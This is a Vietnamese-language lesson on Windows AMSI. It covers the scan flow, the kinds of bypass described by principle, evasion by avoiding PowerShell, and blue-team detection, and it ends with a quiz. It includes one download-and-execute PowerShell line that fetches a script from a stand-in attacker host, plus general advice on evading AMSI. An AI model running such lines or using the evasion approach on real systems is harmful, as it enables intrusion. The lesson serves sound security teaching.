# 1. AMSI

<div class="muc-tieu">

**Sau bài này bạn sẽ:** hiểu AMSI là gì, luồng quét hoạt động ra sao, vì sao các kiểu bypass tồn tại (và vì sao chúng chóng "chết"), và cách blue team phát hiện bypass.

</div>

## Hiểu: AMSI là gì

**AMSI (Antimalware Scan Interface)** là một giao diện của Windows cho phép ứng dụng *gửi nội dung* tới giải pháp antivirus để quét **ngay trước khi thực thi**. Nó giải quyết một vấn đề cụ thể: script (PowerShell, JScript, VBScript, macro Office) thường được *giải mã/giải nén trong bộ nhớ rồi mới chạy*, nên AV quét file trên đĩa không thấy gì. AMSI chèn một điểm quét *sau khi nội dung đã được giải mã nhưng trước khi chạy*.

Các "khách hàng" của AMSI gồm: PowerShell, Windows Script Host, macro VBA trong Office, JavaScript/VBScript, và .NET (từ 4.8).

## Hiểu: luồng quét

Khi PowerShell chuẩn bị chạy một đoạn script, nó gọi qua `amsi.dll`, hàm cốt lõi là **`AmsiScanBuffer`**:

```
PowerShell giải mã script trong bộ nhớ
        │
        ▼
  amsi.dll!AmsiScanBuffer(nội dung)
        │  (AMSI chuyển nội dung cho AV provider qua COM)
        ▼
  AV provider trả về: SẠCH hoặc PHÁT HIỆN
        │
        ├── SẠCH    → script chạy
        └── PHÁT HIỆN → script bị chặn, báo lỗi
```

Điểm mấu chốt cho cả tấn công lẫn phòng thủ: **`AmsiScanBuffer` chạy *bên trong* tiến trình của bạn** (in-process). Nó là code trong không gian bộ nhớ mà — nếu bạn đã chạy được code trong tiến trình đó — bạn có quyền tác động. Đây là gốc rễ của mọi kiểu bypass.

## Hiểu: vì sao bypass tồn tại (phân loại nguyên lý)

AMSI có một *trust boundary* lạ: nó yêu cầu tiến trình (có thể đang chạy code của kẻ tấn công) tự giác gửi nội dung đi quét. Nếu kẻ tấn công kiểm soát tiến trình đó, họ phá được bước quét. Các họ bypass, theo *nguyên lý* (không phải payload cụ thể):

| Họ bypass | Nguyên lý | Vì sao chóng "chết" |
| --- | --- | --- |
| **Vá bộ nhớ** | Ghi đè vài byte đầu của `AmsiScanBuffer` để nó luôn trả "SẠCH" | Chuỗi byte/opcode cố định → bị ký nhận diện |
| **Phản chiếu (reflection)** | Dùng .NET reflection đặt cờ `amsiInitFailed = true` để AMSI tự coi như hỏng | Chuỗi tên biến/kiểu bị signature |
| **Làm hỏng ngữ cảnh** | Phá cấu trúc nội bộ AMSI khiến quá trình quét lỗi | Mẫu lệnh bị nhận diện |
| **Né bằng ngôn ngữ** | Dùng PowerShell v2 (không có AMSI) hoặc gọi tắt qua runtime khác | Downgrade bị chặn/log |
| **Làm rối (obfuscation)** | Biến đổi chuỗi/cấu trúc để không khớp signature, không "tắt" AMSI | Chỉ né *signature*, không né *hành vi* |

::: warning Các "one-liner" nổi tiếng đều đã chết
Những đoạn bypass AMSI lan truyền rộng (vd đoạn reflection của Matt Graeber, hay patch `AmsiScanBuffer` của rasta-mouse) *đều đã bị Microsoft ký nhận diện từ lâu* — dán nguyên si vào là bị chặn ngay, và bị log. Trang này **cố ý không** chép các payload đó, vì (a) chúng vô dụng trên hệ thống cập nhật, và (b) giá trị học nằm ở *nguyên lý*, không ở chuỗi byte. Trong engagement thật, người ta tự biến đổi dựa trên nguyên lý, hoặc tránh né AMSI hoàn toàn bằng cách không dùng PowerShell.
:::

## Hiểu: cách tiếp cận bền hơn — tránh thay vì phá

Vì phá AMSI rất "ồn" và chóng lỗi thời, hướng hiện đại thường là **tránh chạm AMSI ngay từ đầu**:

- **Không dùng PowerShell** cho phần nhạy cảm; chuyển sang code biên dịch (C#, C++) nạp trực tiếp.
- **Thực thi ngoài tầm AMSI** của PowerShell (vd dùng .NET assembly nạp phản chiếu — tuy .NET 4.8 cũng có AMSI).
- **Giảm bề mặt**: làm ít việc "trên đất địch" nhất có thể.

Bài [Living off the land](/evasion/lolbas) và [kỹ thuật né tránh](/evasion/ne-tranh) đi sâu hơn hướng này.

## Ví dụ: vì sao một lệnh "sạch" lại bị chặn

Thử chạy đoạn PowerShell tải công cụ kinh điển:

```powershell
IEX (New-Object Net.WebClient).DownloadString('http://attacker/PowerView.ps1')
```

Trên máy có Defender, lệnh này thường bị chặn ngay với lỗi *"This script contains malicious content and has been blocked by your antivirus software"*. Vì sao? Sau khi PowerShell *tải và giải mã* nội dung PowerView vào bộ nhớ, nó gọi `AmsiScanBuffer` để quét — và chuỗi trong PowerView khớp signature của AV. Không phải việc *tải* bị chặn, mà là *nội dung sau khi giải mã* bị quét.

Điều này cho thấy ba điều: (1) AMSI quét ở đúng thời điểm sau giải mã; (2) đổi tên file/URL vô ích vì nội dung mới là thứ bị quét; (3) muốn vượt phải hoặc làm rối *nội dung*, hoặc vô hiệu AMSI, hoặc tránh dùng PowerShell — mỗi hướng đều có đánh đổi đã nói ở trên.

## Dấu vết & phát hiện (cho blue team)

AMSI bypass *không vô hình*:

- **Event ID 1116/1117** (Defender) khi một bypass đã biết bị bắt.
- **ETW provider `Microsoft-Antimalware-Scan-Interface`** ghi lại các lần quét; việc AMSI "ngừng báo cáo" đột ngột là bất thường.
- **Script Block Logging** (Event **4104**) của PowerShell ghi lại *nội dung script đã giải mã* — kể cả khi AMSI bị vá, log này vẫn bắt được mẫu bypass. Đây là lý do bật Script Block Logging rất giá trị.
- Việc **sửa bộ nhớ `amsi.dll`** của chính tiến trình là tín hiệu mạnh cho EDR theo dõi toàn vẹn bộ nhớ.

## Tự kiểm tra

<div class="mcq">
<p class="mcq-q">1. AMSI giải quyết vấn đề gì mà quét file trên đĩa không làm được?</p>
<ul class="mcq-opts">
<li>Mã hóa ổ đĩa</li>
<li>Chặn kết nối mạng độc</li>
<li data-correct="true">Script giải mã trong bộ nhớ rồi mới chạy; AMSI quét sau giải mã, trước khi thực thi</li>
<li>Quét file trên đĩa nhanh hơn</li>
</ul>
<div class="mcq-exp">

Nhờ đó AMSI bắt được payload bị làm rối trên đĩa — thứ quét tĩnh không thấy.

</div>
</div>

<div class="mcq">
<p class="mcq-q">2. Vì sao "AmsiScanBuffer chạy in-process" là gốc rễ của mọi bypass?</p>
<ul class="mcq-opts">
<li data-correct="true">Hàm quét nằm trong tiến trình kẻ tấn công; nếu kiểm soát tiến trình thì vá/vô hiệu được bước quét</li>
<li>Vì nó chạy ở kernel</li>
<li>Vì nó không bao giờ chạy</li>
<li>Vì nó cần Internet</li>
</ul>
<div class="mcq-exp">

AMSI tin tưởng một tiến trình có thể đang thù địch — đó là điểm yếu thiết kế.

</div>
</div>

<div class="mcq">
<p class="mcq-q">3. Vì sao các one-liner bypass AMSI nổi tiếng không còn tác dụng?</p>
<ul class="mcq-opts">
<li>Vì Microsoft gỡ AMSI</li>
<li data-correct="true">Chúng có chuỗi byte/tên cố định nên đã bị ký nhận diện và bị chặn + log</li>
<li>Vì PowerShell đã bị xóa</li>
<li>Vì chúng cần quyền admin</li>
</ul>
<div class="mcq-exp">

Bypass chỉ né *signature*; sửa bộ nhớ amsi.dll vẫn bị EDR theo dõi toàn vẹn phát hiện.

</div>
</div>

<div class="mcq">
<p class="mcq-q">4. Blue team dùng log nào để bắt bypass dù AMSI đã bị vá?</p>
<ul class="mcq-opts">
<li>Log DNS</li>
<li>Log firewall</li>
<li>Log đăng nhập 4624</li>
<li data-correct="true">PowerShell Script Block Logging (Event 4104)</li>
</ul>
<div class="mcq-exp">

4104 ghi nội dung script đã giải mã độc lập với AMSI, nên vẫn thấy mẫu bypass.

</div>
</div>

→ Tiếp theo: [2. Cơ chế EDR](/evasion/edr-co-che)
